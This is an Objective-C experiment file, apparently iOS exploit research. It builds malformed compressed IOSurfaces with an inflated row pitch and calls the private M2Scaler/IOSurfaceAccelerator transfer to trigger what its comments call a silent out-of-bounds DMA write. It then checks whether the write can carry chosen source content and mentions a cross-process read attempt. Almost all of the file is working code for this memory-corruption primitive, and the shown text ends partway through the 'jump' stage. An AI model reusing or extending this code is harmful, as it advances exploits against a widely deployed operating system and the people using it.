// poc_m2s_write_content.m
//
// Device-side experiment (arm64e, iOS 27.0).
// Task 32: (A) can the silent OOB row write carry SOURCE-derived content,
//          (B) cross-process read attempt in the shared M2Scaler DART space.
//
// Stages (each may be requested on the command line; they run in order):
//
//   ctl   : CONTROL.  Natural DST pitch, matched 16x1024 type-3 BGRA source
//           and destination, 1:1, no crop/rotation.  Transfer(src=W,dst=V).
//           Scan V's tile-data region for the unique source pattern
//           word(x,y)=0xA0C00000|(y<<12)|x.  If the control carries source
//           content, W is a decodable stream and the jump's fill is DST-side.
//
//   big   : V = 16x1024 DST with pitch 0x80000 but a 32 MiB allocation, so
//           every walked row (k*0x80000, k=0..63) is INSIDE V's own DART
//           mapping.  No OOB at all.  Scan V's rows for the source pattern.
//           If still magenta -> the fill is the pitch/geometry config, not
//           the OOB destination.  If source -> OOB is the discriminator.
//
//   jump  : the proven silent OOB write (V DST pitch 0x80000 natural alloc,
//           W 64 MiB SRC).  Diff W for the payload (baseline re-run).
//
//   lin   : V = LINEAR BGRA DST with inflated pitch (plane bytesPerRow
//           override) + W natural type-3 SRC.  Rows are raw pixels on the
//           DST side; if the fill was a compressed-DST artifact the payload
//           should become source-derived.
//
// Crash oracle only: no payload, no kread/kwrite of kernel memory, no
// persistence.  Every risky step is logged and fsynced before it is issued.

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import <signal.h>
#import <stdarg.h>
#import <stdint.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <errno.h>
#import <unistd.h>
#import <fcntl.h>
#import <dlfcn.h>

typedef struct __IOSurface *IOSurfaceRef;

typedef IOSurfaceRef (*ios_create_t)(CFDictionaryRef);
typedef uint32_t     (*ios_get_id_t)(IOSurfaceRef);
typedef size_t       (*ios_get_w_t)(IOSurfaceRef);
typedef size_t       (*ios_get_h_t)(IOSurfaceRef);
typedef size_t       (*ios_get_bpr_t)(IOSurfaceRef);
typedef size_t       (*ios_get_alloc_t)(IOSurfaceRef);
typedef size_t       (*ios_get_planes_t)(IOSurfaceRef);
typedef size_t       (*ios_get_plane_size_t)(IOSurfaceRef, size_t);
typedef size_t       (*ios_get_plane_off_t)(IOSurfaceRef, size_t);
typedef void *       (*ios_get_base_t)(IOSurfaceRef);
typedef void *       (*ios_get_base_plane_t)(IOSurfaceRef, size_t);
typedef uint32_t     (*ios_plane_u32_t)(IOSurfaceRef, size_t);
typedef bool         (*ios_needs_bind_t)(IOSurfaceRef);
typedef kern_return_t (*ios_bind_accel_t)(IOSurfaceRef, uint32_t, uint32_t);
typedef kern_return_t (*ios_lock_t)(IOSurfaceRef, uint32_t, void *);
typedef kern_return_t (*ios_unlock_t)(IOSurfaceRef, uint32_t, void *);

typedef struct __IOSurfaceAccelerator *IOSurfaceAcceleratorRef;
typedef uint64_t (*ia_create_t)(CFAllocatorRef, CFDictionaryRef, IOSurfaceAcceleratorRef *);
typedef uint64_t (*ia_getsvc_t)(IOSurfaceAcceleratorRef, uint32_t *, uint32_t *);
typedef int32_t (*ia_transfer_t)(IOSurfaceAcceleratorRef, IOSurfaceRef, IOSurfaceRef,
                                CFDictionaryRef, uintptr_t, uintptr_t, uintptr_t);

static ios_create_t      ios_create;
static ios_get_id_t      ios_get_id;
static ios_get_w_t       ios_get_w;
static ios_get_h_t       ios_get_h;
static ios_get_bpr_t     ios_get_bpr;
static ios_get_alloc_t   ios_get_alloc;
static ios_get_planes_t  ios_get_planes;
static ios_get_plane_size_t ios_get_plane_size;
static ios_get_plane_off_t  ios_get_plane_off;
static ios_get_base_t    ios_get_base;
static ios_get_base_plane_t ios_get_base_plane;
static ios_plane_u32_t   ios_get_comp_type;
static ios_plane_u32_t   ios_get_addr_fmt;
static ios_plane_u32_t   ios_get_wict;
static ios_plane_u32_t   ios_get_hict;
static ios_plane_u32_t   ios_get_bptd;
static ios_plane_u32_t   ios_get_bprtd;
static ios_needs_bind_t  ios_needs_bind;
static ios_bind_accel_t  ios_bind_accel;
static ios_lock_t        ios_lock;
static ios_unlock_t      ios_unlock;

static ia_create_t ia_create;
static ia_getsvc_t ia_getsvc;
static ia_transfer_t ia_transfer;
static IOSurfaceAcceleratorRef gAcc;

#define PAGE 16384u
static int gTransforms;
static int gCap = 8;
static uint64_t gCalPitch = 0x80000;
static uint64_t gVictimAlloc = 64ull * 1024ull * 1024ull;

// ---------------------------------------------------------------------------
// Logging: every line fsynced so the last one survives a panic.
// ---------------------------------------------------------------------------
static int gFD = -1;

static void logOpen(void) {
    NSArray<NSString *> *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                                   NSUserDomainMask, YES);
    if (docs.count == 0) return;
    NSString *p = [docs.firstObject stringByAppendingPathComponent:@"kread_m2s_wc.log"];
    gFD = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    printf("M2S-WC log: %s fd=%d\n", p.fileSystemRepresentation, gFD);
}

static void LOG(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    printf("%s\n", s.UTF8String);
    if (gFD < 0) return;
    NSData *d = [[s stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    const uint8_t *b = d.bytes; size_t left = d.length;
    while (left > 0) { ssize_t n = write(gFD, b, left); if (n <= 0) break; b += n; left -= (size_t)n; }
    fsync(gFD);
}

static const char *kr_name(kern_return_t kr) {
    switch (kr) {
        case KERN_SUCCESS:          return "kIOReturnSuccess";
        case kIOReturnBadArgument:  return "kIOReturnBadArgument(0xe00002c2)";
        case kIOReturnUnsupported:  return "kIOReturnUnsupported(0xe00002c7)";
        case kIOReturnNotFound:     return "kIOReturnNotFound(0xe00002f0)";
        case kIOReturnNotPermitted: return "kIOReturnNotPermitted";
        case kIOReturnNoDevice:     return "kIOReturnNoDevice";
        case 0xe00002d1:            return "kIOReturnBadMedia(0xe00002d1=validator)";
        default:                    return "other";
    }
}

static void onSignal(int sig) {
    LOG(@"M2S-WC! SIGNAL %d (%s) -- userspace crash oracle hit, re-raising", sig, strsignal(sig));
    signal(sig, SIG_DFL); raise(sig);
}

// ---------------------------------------------------------------------------
// Dictionary helpers
// ---------------------------------------------------------------------------
static void set_num(CFMutableDictionaryRef d, CFStringRef k, int64_t v) {
    CFNumberRef n = CFNumberCreate(kCFAllocatorDefault, kCFNumberSInt64Type, &v);
    CFDictionarySetValue(d, k, n);
    CFRelease(n);
}
static CFMutableDictionaryRef new_dict(void) {
    return CFDictionaryCreateMutable(kCFAllocatorDefault, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
}

// ---------------------------------------------------------------------------
// type-3 / af-5 plane builder. allocOverride 0 -> planeSize+64 (natural).
// ---------------------------------------------------------------------------
static IOSurfaceRef make_plane(NSString *tag, uint32_t w, uint32_t h, uint32_t bptd,
                               uint64_t planeOffset, uint64_t allocOverride, uint64_t pitch) {
    if (!ios_create) return NULL;
    uint64_t tile = 16;
    uint64_t tilesX = (w + tile - 1) / tile;
    uint64_t tilesY = (h + tile - 1) / tile;
    uint64_t bprtd = tilesX * bptd;
    uint64_t bprh = tilesX * 8;
    uint64_t dataRegion = tilesY * bprtd;
    uint64_t hdrRegion = ((tilesY * bprh) + 127) & ~127ull;
    uint64_t planeSize = dataRegion + hdrRegion;
    uint64_t alloc = allocOverride ? allocOverride : (planeSize + 64);

    CFMutableDictionaryRef p = new_dict();
    set_num(p, CFSTR("IOSurfaceAllocSize"), (int64_t)alloc);
    set_num(p, CFSTR("IOSurfaceElementHeight"), 1);
    set_num(p, CFSTR("IOSurfaceElementWidth"), 1);
    set_num(p, CFSTR("IOSurfaceHeight"), h);
    set_num(p, CFSTR("IOSurfacePixelFormat"), 'BGRA');
    set_num(p, CFSTR("IOSurfacePixelSizeCastingAllowed"), 1);
    set_num(p, CFSTR("IOSurfaceSubsampling"), 1);
    set_num(p, CFSTR("IOSurfaceWidth"), w);

    CFMutableDictionaryRef pl = new_dict();
    set_num(pl, CFSTR("IOSurfaceAddressFormat"), 5);
    set_num(pl, CFSTR("IOSurfacePlaneBase"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneBitsPerElement"), 32);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerCompressedTileHeader"), 8);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerElement"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups"), bprh);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerTileData"), bptd);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileDataRegionOffset"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeaderRegionOffset"), dataRegion);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileHeight"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneCompressedTileWidth"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneCompressionType"), 3);
    set_num(pl, CFSTR("IOSurfacePlaneElementHeight"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneElementWidth"), tile);
    set_num(pl, CFSTR("IOSurfacePlaneHeight"), h);
    set_num(pl, CFSTR("IOSurfacePlaneHeightInCompressedTiles"), tilesY);
    set_num(pl, CFSTR("IOSurfacePlaneHorizontalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneOffset"), (int64_t)planeOffset);
    set_num(pl, CFSTR("IOSurfacePlaneSize"), planeSize);
    set_num(pl, CFSTR("IOSurfacePlaneVerticalPixelOffsetWithinCompressedTileArray"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneWidth"), w);
    set_num(pl, CFSTR("IOSurfacePlaneWidthInCompressedTiles"), tilesX);
    if (pitch) set_num(pl, CFSTR("IOSurfacePlaneBytesPerRow"), (int64_t)pitch);

    const void *one = pl;
    CFArrayRef arr = CFArrayCreate(kCFAllocatorDefault, &one, 1, &kCFTypeArrayCallBacks);
    CFDictionarySetValue(p, CFSTR("IOSurfacePlaneInfo"), arr);
    CFRelease(arr); CFRelease(pl);

    errno = 0;
    IOSurfaceRef s = ios_create(p);
    LOG(@"M2S-WC make %@ %ux%u bptd=%u planeOff=0x%llx pitch=%llu planeSize=%llu alloc=%llu -> %s errno=%d",
        tag, w, h, bptd, (unsigned long long)planeOffset, (unsigned long long)pitch,
        (unsigned long long)planeSize, (unsigned long long)alloc, s ? "OK" : "NULL", errno);
    CFRelease(p);
    return s;
}

// Linear BGRA plane with an app-requested bytesPerRow (pitch register).
static IOSurfaceRef make_linear(NSString *tag, uint32_t w, uint32_t h,
                                uint64_t allocOverride, uint64_t pitch) {
    if (!ios_create) return NULL;
    uint64_t planeSize = (uint64_t)pitch * h;
    uint64_t alloc = allocOverride ? allocOverride : planeSize + 64;

    CFMutableDictionaryRef p = new_dict();
    set_num(p, CFSTR("IOSurfaceAllocSize"), (int64_t)alloc);
    set_num(p, CFSTR("IOSurfaceWidth"), w);
    set_num(p, CFSTR("IOSurfaceHeight"), h);
    set_num(p, CFSTR("IOSurfacePixelFormat"), 'BGRA');
    set_num(p, CFSTR("IOSurfaceBytesPerElement"), 4);
    set_num(p, CFSTR("IOSurfacePixelSizeCastingAllowed"), 1);

    CFMutableDictionaryRef pl = new_dict();
    set_num(pl, CFSTR("IOSurfaceAddressFormat"), 0);
    set_num(pl, CFSTR("IOSurfacePlaneWidth"), w);
    set_num(pl, CFSTR("IOSurfacePlaneHeight"), h);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerElement"), 4);
    set_num(pl, CFSTR("IOSurfacePlaneBitsPerElement"), 32);
    set_num(pl, CFSTR("IOSurfacePlaneBytesPerRow"), (int64_t)pitch);
    set_num(pl, CFSTR("IOSurfacePlaneSize"), planeSize);

    const void *one = pl;
    CFArrayRef arr = CFArrayCreate(kCFAllocatorDefault, &one, 1, &kCFTypeArrayCallBacks);
    CFDictionarySetValue(p, CFSTR("IOSurfacePlaneInfo"), arr);
    CFRelease(arr); CFRelease(pl);

    errno = 0;
    IOSurfaceRef s = ios_create(p);
    LOG(@"M2S-WC make %@ LINEAR %ux%u pitch=%llu planeSize=%llu alloc=%llu -> %s errno=%d",
        tag, w, h, (unsigned long long)pitch, (unsigned long long)planeSize,
        (unsigned long long)alloc, s ? "OK" : "NULL", errno);
    CFRelease(p);
    return s;
}

static void describe(NSString *tag, IOSurfaceRef s) {
    if (!s) { LOG(@"M2S-WC %@ surface=NULL", tag); return; }
    size_t n = ios_get_planes ? ios_get_planes(s) : 0;
    void *base = ios_get_base ? ios_get_base(s) : NULL;
    LOG(@"M2S-WC %@ id=%u %zux%zu bpr=%zu alloc=0x%zx planes=%zu base=%p",
        tag, ios_get_id ? ios_get_id(s) : 0,
        ios_get_w ? ios_get_w(s) : 0, ios_get_h ? ios_get_h(s) : 0,
        ios_get_bpr ? ios_get_bpr(s) : 0, ios_get_alloc ? ios_get_alloc(s) : 0, n, base);
}

static void bind_surface(IOSurfaceRef s) {
    if (!s) return;
    uint32_t sid = ios_get_id ? ios_get_id(s) : 0;
    bool needs = ios_needs_bind ? ios_needs_bind(s) : false;
    LOG(@"M2S-WC bind id=%u needsBindAccel=%d", sid, (int)needs);
    if (needs && ios_bind_accel) {
        kern_return_t kr = ios_bind_accel(s, 0, 0);
        LOG(@"M2S-WC bind id=%u rc=0x%08x (%s)", sid, kr, kr_name(kr));
    }
}

static int32_t do_transfer(const char *cell, IOSurfaceRef src, IOSurfaceRef dst,
                           CFDictionaryRef opts) {
    if (!ia_transfer) { LOG(@"M2S-WC %s SKIP (no TransferSurface)", cell); return -1; }
    if (gTransforms >= gCap) { LOG(@"M2S-WC %s SKIP (transform cap %d)", cell, gCap); return -1; }
    LOG(@"M2S-WC-CALL %s TransferSurface(srcID=%u,dstID=%u,options=%s) -- risky step follows",
        cell, src && ios_get_id ? ios_get_id(src) : 0, dst && ios_get_id ? ios_get_id(dst) : 0,
        opts ? "dict" : "NULL");
    gTransforms++;
    int32_t r = ia_transfer(gAcc, src, dst, opts, 0, 0, 0);
    LOG(@"M2S-WC %s rc=0x%08x (%s)", cell, (uint32_t)r, kr_name((kern_return_t)r));
    return r;
}

// ---------------------------------------------------------------------------
// Pattern helpers: word(x,y) = 0xA0C00000 | (y<<12) | x over the tile data
// region, 0x11 tile headers, 0x5A sentinel.
// ---------------------------------------------------------------------------
#define CAL_W 16u
#define CAL_H 1024u
#define CAL_DATA (64u * 1024u)   // tilesY * bprtd = 64 * 1024
#define CAL_HDR  (0x200u)
#define CAL_PLANE (CAL_DATA + CAL_HDR)

static uint32_t src_word(uint32_t x, uint32_t y) {
    return 0xA0C00000u | ((y & 0xfffu) << 12) | (x & 0xfffu);
}
static int decode_word(uint32_t w, uint32_t *x, uint32_t *y) {
    if ((w & 0xfff00000u) != 0xA0C00000u) return 0;
    *x = w & 0xfffu;
    *y = (w >> 12) & 0xfffu;
    if (*x >= CAL_W || *y >= CAL_H) return 0;
    return 1;
}
static void fill_pattern(uint8_t *b, size_t n) {
    for (size_t i = 0; i < n; i++) {
        if (i < CAL_DATA) {
            size_t pix = i >> 2;
            uint32_t w = src_word((uint32_t)(pix % CAL_W), (uint32_t)((pix / CAL_W) % CAL_H));
            b[i] = (uint8_t)((w >> (8 * (i & 3))) & 0xff);
        } else if (i < CAL_PLANE) {
            b[i] = 0x11;
        } else {
            b[i] = 0x5A;
        }
    }
}

// Count 32-bit words in [b, b+n) that invert to the source pattern.
static size_t count_src_words(uint8_t *b, size_t n, const char *tag, int dump) {
    size_t matches = 0, magenta = 0;
    for (size_t o = 0; o + 4 <= n; o += 4) {
        uint32_t w; memcpy(&w, b + o, 4);
        uint32_t x, y;
        if (decode_word(w, &x, &y)) {
            if (matches < 8 && dump) LOG(@"M2S-WC %s +0x%05zx = %08x -> src(x=%u,y=%u)", tag, o, w, x, y);
            matches++;
        } else if (w == 0xffff00ffu) magenta++;
    }
    LOG(@"M2S-WC %s words=%zu src-matches=%zu magenta=%zu",
        tag, n / 4, matches, magenta);
    return matches;
}

static size_t changed_bytes(uint8_t *b, size_t n, uint8_t fill) {
    size_t c = 0;
    for (size_t i = 0; i < n; i++) if (b[i] != fill) c++;
    return c;
}

// wait until the changed-byte count over n bytes is stable for ~1.5 s
static void waitStable(NSString *tag, IOSurfaceRef s, uint8_t fill, size_t n) {
    size_t last = (size_t)-1; int stable = 0;
    for (int t = 0; t < 24; t++) {
        usleep(250000);
        if (ios_lock(s, 0, NULL) != KERN_SUCCESS) break;
        uint8_t *b = (uint8_t *)ios_get_base(s);
        size_t c = changed_bytes(b, n, fill);
        ios_unlock(s, 0, NULL);
        if (c == last) {
            if (++stable >= 6) { LOG(@"M2S-WC %@ DMA stable: changed=%zu after %d ms", tag, c, (t + 1) * 250); return; }
        } else { stable = 0; last = c; }
    }
    LOG(@"M2S-WC %@ DMA wait ended (last=%zu)", tag, last);
}

// ---------------------------------------------------------------------------
// ctl: natural DST pitch, matched geometry/format, 1:1.
// ---------------------------------------------------------------------------
static void stageCtl(void) {
    LOG(@"M2S-WC-CTL BEGIN natural DST/SRC 16x1024 type-3 BGRA 1:1");
    IOSurfaceRef V = make_plane(@"CTL-V-dst", CAL_W, CAL_H, 1024, 0, 0, 0);
    IOSurfaceRef W = make_plane(@"CTL-W-src", CAL_W, CAL_H, 1024, 0, 0, 0);
    describe(@"CTL-V-dst", V);
    describe(@"CTL-W-src", W);
    if (!V || !W) { LOG(@"M2S-WC-CTL REFUSE"); if (V) CFRelease(V); if (W) CFRelease(W); return; }
    bind_surface(V);
    bind_surface(W);

    size_t valloc = ios_get_alloc ? ios_get_alloc(V) : 0;
    size_t walloc = ios_get_alloc ? ios_get_alloc(W) : 0;
    uint8_t *vb = (uint8_t *)ios_get_base(V);
    uint8_t *wb = (uint8_t *)ios_get_base(W);
    if (!vb || !wb) { LOG(@"M2S-WC-CTL REFUSE vb=%p wb=%p", vb, wb); CFRelease(V); CFRelease(W); return; }

    if (ios_lock(W, 0, NULL) == KERN_SUCCESS) { fill_pattern(wb, walloc); ios_unlock(W, 0, NULL); }
    if (ios_lock(V, 0, NULL) == KERN_SUCCESS) { memset(vb, 0x7E, valloc); ios_unlock(V, 0, NULL); }
    LOG(@"M2S-WC-CTL W pattern over 0x%x data, hdr 0x11; V 0x7E over 0x%zx", CAL_DATA, valloc);

    do_transfer("ctl", W, V, NULL);
    waitStable(@"CTL-V", V, 0x7E, valloc < CAL_PLANE ? valloc : CAL_PLANE);

    if (ios_lock(V, 0, NULL) != KERN_SUCCESS) { LOG(@"M2S-WC-CTL V lock FAILED"); CFRelease(V); CFRelease(W); return; }
    count_src_words(vb, CAL_DATA, "CTL-V-data", 1);
    for (size_t r = 0; r < 8; r++) {
        uint32_t *w = (uint32_t *)(vb + r * 1024);
        LOG(@"M2S-WC-CTL V tilerow %zu: %08x %08x %08x %08x", r, w[0], w[1], w[2], w[3]);
    }
    ios_unlock(V, 0, NULL);
    LOG(@"M2S-WC-CTL VERDICT done (see src-matches above)");
    CFRelease(V); CFRelease(W);
}

// ---------------------------------------------------------------------------
// big: inflated pitch, but the allocation covers every walked row (no OOB).
// ---------------------------------------------------------------------------
static void stageBig(void) {
    uint64_t need = 64ull * 0x80000ull;            // tilesY * pitch
    uint64_t alloc = need + 0x4000;                // one extra page
    LOG(@"M2S-WC-BIG BEGIN V DST pitch=0x80000 alloc=0x%llx (rows 0..63 all inside V) W natural",
        (unsigned long long)alloc);
    IOSurfaceRef V = make_plane(@"BIG-V-dst", CAL_W, CAL_H, 1024, 0, alloc, 0x80000);
    IOSurfaceRef W = make_plane(@"BIG-W-src", CAL_W, CAL_H, 1024, 0, 0, 0);
    describe(@"BIG-V-dst", V);
    describe(@"BIG-W-src", W);
    if (!V || !W) { LOG(@"M2S-WC-BIG REFUSE"); if (V) CFRelease(V); if (W) CFRelease(W); return; }
    bind_surface(V);
    bind_surface(W);

    size_t valloc = ios_get_alloc ? ios_get_alloc(V) : 0;
    size_t walloc = ios_get_alloc ? ios_get_alloc(W) : 0;
    uint8_t *vb = (uint8_t *)ios_get_base(V);
    uint8_t *wb = (uint8_t *)ios_get_base(W);
    if (!vb || !wb || valloc < need) { LOG(@"M2S-WC-BIG REFUSE vb=%p wb=%p valloc=0x%zx", vb, wb, valloc); CFRelease(V); CFRelease(W); return; }

    if (ios_lock(W, 0, NULL) == KERN_SUCCESS) { fill_pattern(wb, walloc); ios_unlock(W, 0, NULL); }
    if (ios_lock(V, 0, NULL) == KERN_SUCCESS) { memset(vb, 0x7E, valloc); ios_unlock(V, 0, NULL); }
    LOG(@"M2S-WC-BIG W pattern; V 0x7E over 0x%zx", valloc);

    do_transfer("big", W, V, NULL);

    // wait on the landing rows only (32 MiB of 0x7E would be slow to poll)
    size_t last = (size_t)-1; int stable = 0;
    for (int t = 0; t < 24; t++) {
        usleep(250000);
        if (ios_lock(V, 0, NULL) != KERN_SUCCESS) break;
        size_t c = 0;
        for (int k = 0; k < 64; k++) c += changed_bytes(vb + (size_t)k * 0x80000, 64, 0x7E);
        ios_unlock(V, 0, NULL);
        if (c == last) { if (++stable >= 6) { LOG(@"M2S-WC-BIG DMA stable: changed(row bytes)=%zu after %d ms", c, (t + 1) * 250); break; } }
        else { stable = 0; last = c; }
    }

    if (ios_lock(V, 0, NULL) != KERN_SUCCESS) { LOG(@"M2S-WC-BIG V lock FAILED"); CFRelease(V); CFRelease(W); return; }
    size_t tot = 0, mag = 0, srcm = 0;
    for (int k = 0; k < 64; k++) {
        uint32_t *w = (uint32_t *)(vb + (size_t)k * 0x80000);
        size_t m = 0, mg = 0;
        for (int q = 0; q < 16; q++) {
            uint32_t x, y;
            if (decode_word(w[q], &x, &y)) m++;
            else if (w[q] == 0xffff00ffu) mg++;
        }
        tot += 16; srcm += m; mag += mg;
        if (k < 8 || (m && k < 64))
            LOG(@"M2S-WC-BIG V row %d @0x%05x: %08x %08x %08x %08x src=%zu magenta=%zu",
                k, k * 0x80000, w[0], w[1], w[2], w[3], m, mg);
    }
    LOG(@"M2S-WC-BIG V rows words=%zu src-matches=%zu magenta=%zu", tot, srcm, mag);
    count_src_words(vb, CAL_DATA, "BIG-V-data", 0);
    ios_unlock(V, 0, NULL);
    LOG(@"M2S-WC-BIG VERDICT %s", srcm ? "inflated-pitch DST carries SOURCE content when in-bounds"
                                      : "inflated-pitch DST is FILL even when in-bounds");
    CFRelease(V); CFRelease(W);
}

// ---------------------------------------------------------------------------
// chain: make a VALID compressed source with the engine itself, then use it.
//   T1 gen  : linear BGRA L (pattern) -> compressed W2 (64 MiB alloc)
//   T2 ctl  : W2 -> V natural          (does a valid source deliver pixels?)
//   T3 jump : W2 -> V2 inflated pitch  (does the OOB write carry them?)
// A gap > DART cache TTL between transforms forces fresh first-fit placement.
// ---------------------------------------------------------------------------
static uint64_t gGapUs = 2600000;

static void stageChain(void) {
    LOG(@"M2S-WC-CHAIN BEGIN L linear 16x1024 pattern -> W2 compressed(64MiB) -> V/V2");
    IOSurfaceRef L  = make_linear(@"CH-L-src", CAL_W, CAL_H, 0, CAL_W * 4);
    IOSurfaceRef W2 = make_plane(@"CH-W2-comp", CAL_W, CAL_H, 1024, 0, gVictimAlloc, 0);
    IOSurfaceRef V  = make_plane(@"CH-V-ctl", CAL_W, CAL_H, 1024, 0, 0, 0);
    describe(@"CH-L-src", L);
    describe(@"CH-W2-comp", W2);
    describe(@"CH-V-ctl", V);
    if (!L || !W2 || !V) { LOG(@"M2S-WC-CHAIN REFUSE"); if (L) CFRelease(L); if (W2) CFRelease(W2); if (V) CFRelease(V); return; }
    bind_surface(L); bind_surface(W2); bind_surface(V);

    size_t lalloc = ios_get_alloc ? ios_get_alloc(L) : 0;
    size_t walloc = ios_get_alloc ? ios_get_alloc(W2) : 0;
    size_t valloc = ios_get_alloc ? ios_get_alloc(V) : 0;
    uint8_t *lb = (uint8_t *)ios_get_base(L);
    uint8_t *wb = (uint8_t *)ios_get_base(W2);
    uint8_t *vb = (uint8_t *)ios_get_base(V);
    if (!lb || !wb || !vb) { LOG(@"M2S-WC-CHAIN REFUSE lb=%p wb=%p vb=%p", lb, wb, vb); CFRelease(L); CFRelease(W2); CFRelease(V); return; }

    if (ios_lock(L, 0, NULL) == KERN_SUCCESS) { fill_pattern(lb, lalloc < CAL_DATA ? lalloc : CAL_DATA); ios_unlock(L, 0, NULL); }
    if (ios_lock(W2, 0, NULL) == KERN_SUCCESS) { memset(wb, 0x5A, walloc); ios_unlock(W2, 0, NULL); }
    if (ios_lock(V, 0, NULL) == KERN_SUCCESS) { memset(vb, 0x7E, valloc); ios_unlock(V, 0, NULL); }
    LOG(@"M2S-WC-CHAIN L pattern (linear, word=y*16+x), W2 0x5A, V 0x7E");

    // T1: generate a valid compressed stream in W2.
    do_transfer("chain-gen", L, W2, NULL);
    waitStable(@"CHAIN-W2", W2, 0x5A, CAL_PLANE);
    if (ios_lock(W2, 0, NULL) == KERN_SUCCESS) {
        uint32_t *w = (uint32_t *)wb;
        LOG(@"M2S-WC-CHAIN W2 tile row 0 after gen: %08x %08x %08x %08x", w[0], w[1], w[2], w[3]);
        LOG(@"M2S-WC-CHAIN W2 hdr @0x10000: %02x %02x %02x %02x", wb[0x10000], wb[0x10001], wb[0x10002], wb[0x10003]);
        ios_unlock(W2, 0, NULL);
    }

    usleep((useconds_t)gGapUs);

    // T2: control - valid compressed source -> natural DST.
    do_transfer("chain-ctl", W2, V, NULL);
    waitStable(@"CHAIN-V", V, 0x7E, valloc < CAL_PLANE ? valloc : CAL_PLANE);
    if (ios_lock(V, 0, NULL) == KERN_SUCCESS) {
        count_src_words(vb, CAL_DATA, "CHAIN-V-data", 1);
        for (size_t r = 0; r < 8; r++) {
            uint32_t *w = (uint32_t *)(vb + r * 1024);
            LOG(@"M2S-WC-CHAIN V tilerow %zu: %08x %08x %08x %08x", r, w[0], w[1], w[2], w[3]);
        }
        ios_unlock(V, 0, NULL);
    }
    CFRelease(V);

    usleep((useconds_t)gGapUs);

    // T3: jump with the valid source; W2 is source and absorber.
    IOSurfaceRef V2 = make_plane(@"CH-V2-pitch", CAL_W, CAL_H, 1024, 0, 0, gCalPitch);
    describe(@"CH-V2-pitch", V2);
    if (!V2) { CFRelease(L); CFRelease(W2); return; }
    bind_surface(V2);
    size_t v2alloc = ios_get_alloc ? ios_get_alloc(V2) : 0;
    uint8_t *v2b = (uint8_t *)ios_get_base(V2);
    if (v2b && ios_lock(V2, 0, NULL) == KERN_SUCCESS) { memset(v2b, 0x7E, v2alloc); ios_unlock(V2, 0, NULL); }

    do_transfer("chain-jump", W2, V2, NULL);

    size_t last = (size_t)-1; int stable = 0;
    for (int t = 0; t < 24; t++) {
        usleep(250000);
        if (ios_lock(W2, 0, NULL) != KERN_SUCCESS) break;
        size_t c = 0;
        for (size_t p = 5; p < walloc / PAGE; p++) {
            uint32_t w0; memcpy(&w0, wb + p * PAGE, 4);
            if (w0 != 0x5A5A5A5Au) c++;
        }
        ios_unlock(W2, 0, NULL);
        if (c == last) { if (++stable >= 6) { LOG(@"M2S-WC-CHAIN jump stable: changed pages=%zu after %d ms", c, (t + 1) * 250); break; } }
        else { stable = 0; last = c; }
    }

    if (ios_lock(W2, 0, NULL) == KERN_SUCCESS) {
        size_t srcm = 0, mag = 0, pages = 0, total = 0, first = (size_t)-1, lastb = 0, words = 0;
        for (size_t p = 5; p < walloc / PAGE; p++) {
            size_t n = 0;
            for (size_t i = 0; i < PAGE; i++) {
                if (wb[p * PAGE + i] != 0x5A) { n++; total++; if (first == (size_t)-1) first = p * PAGE + i; lastb = p * PAGE + i; }
            }
            if (n) {
                pages++;
                if (pages <= 6) {
                    uint32_t *w = (uint32_t *)(wb + p * PAGE);
                    LOG(@"M2S-WC-CHAIN W2 page 0x%zx CHANGED %zu/%u words: %08x %08x %08x %08x",
                        p * PAGE, n, PAGE, w[0], w[1], w[2], w[3]);
                }
            }
        }
        for (size_t p = 5; p < walloc / PAGE; p++) {
            uint32_t *w = (uint32_t *)(wb + p * PAGE);
            for (size_t q = 0; q < 64 / 4; q++) {
                if (wb[p * PAGE + q * 4] != 0x5A) {
                    words++;
                    uint32_t x, y;
                    if (decode_word(w[q], &x, &y)) srcm++;
                    else if (w[q] == 0xffff00ffu) mag++;
                }
            }
        }
        LOG(@"M2S-WC-CHAIN W2 sentinel-region DIFF total=%zu first=0x%zx last=0x%zx pages=%zu words=%zu src-matches=%zu magenta=%zu",
            total, first, lastb, pages, words, srcm, mag);
        ios_unlock(W2, 0, NULL);
    }
    LOG(@"M2S-WC-CHAIN VERDICT done");
    CFRelease(V2); CFRelease(W2); CFRelease(L);
}

// ---------------------------------------------------------------------------
// jump: the proven silent OOB write.
// ---------------------------------------------------------------------------
static void stageJump(void) {
    LOG(@"M2S-WC-JUMP BEGIN V=16x1024 DST pitch=0x%llx, W=16x1024 SRC alloc=0x%llx",
        (unsigned long long)gCalPitch, (unsigned long long)gVictimAlloc);
    IOSurfaceRef V = make_plane(@"JUMP-V-pitch", CAL_W, CAL_H, 1024, 0, 0, gCalPitch);
    IOSurfaceRef W = make_plane(@"JUMP-W-victim", CAL_W, CAL_H, 1024, 0, gVictimAlloc, 0);
    describe(@"JUMP-V-pitch", V);
    describe(@"JUMP-W-victim", W);
    if (!V || !W) { LOG(@"M2S-WC-JUMP REFUSE"); if (V) CFRelease(V); if (W) CFRelease(W); return; }
    LOG(@"M2S-WC-JUMP bind order: V (DST) then W (SRC)");
    bind_surface(V);
    bind_surface(W);

    size_t walloc = ios_get_alloc ? ios_get_alloc(W) : 0;
    size_t valloc = ios_get_alloc ? ios_get_alloc(V) : 0;
